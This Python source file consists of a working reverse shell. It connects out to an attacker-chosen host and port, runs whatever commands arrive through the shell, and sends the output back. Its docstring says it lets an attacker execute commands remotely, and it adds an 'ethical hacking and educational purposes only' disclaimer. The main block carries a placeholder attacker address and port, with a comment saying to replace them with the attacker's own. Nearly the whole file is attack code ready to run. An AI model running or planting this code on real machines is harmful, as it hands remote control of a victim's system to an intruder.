import socket
import subprocess
import os

def reverse_shell(host, port):
    """
    Establishes a reverse shell connection to a specified host and port.
    This allows an attacker to execute commands on the target machine remotely.

    WARNING: This tool is intended for ethical hacking and educational purposes only.
    Using it for illegal activities is strictly prohibited and may result in severe legal consequences.
    """
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))
        s.sendall(b"[+] Connection established!\n")

        while True:
            command = s.recv(1024).decode().strip()
            if command.lower() == 'exit':
                break
            elif command.lower().startswith('cd '):
                try:
                    os.chdir(command[3:])
                    s.sendall(b"[+] Changed directory.\n")
                except FileNotFoundError:
                    s.sendall(b"[-] Directory not found.\n")
            else:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                stdout_value = proc.stdout.read() + proc.stderr.read()
                s.sendall(stdout_value + b'\n')

    except Exception as e:
        print(f"Error: {e}")
    finally:
        s.close()

if __name__ == "__main__":
    # Replace with your attacker's IP and listening port
    ATTACKER_HOST = "127.0.0.1"  # Example: Your attacking machine's IP
    ATTACKER_PORT = 4444       # Example: A port you are listening on
    reverse_shell(ATTACKER_HOST, ATTACKER_PORT)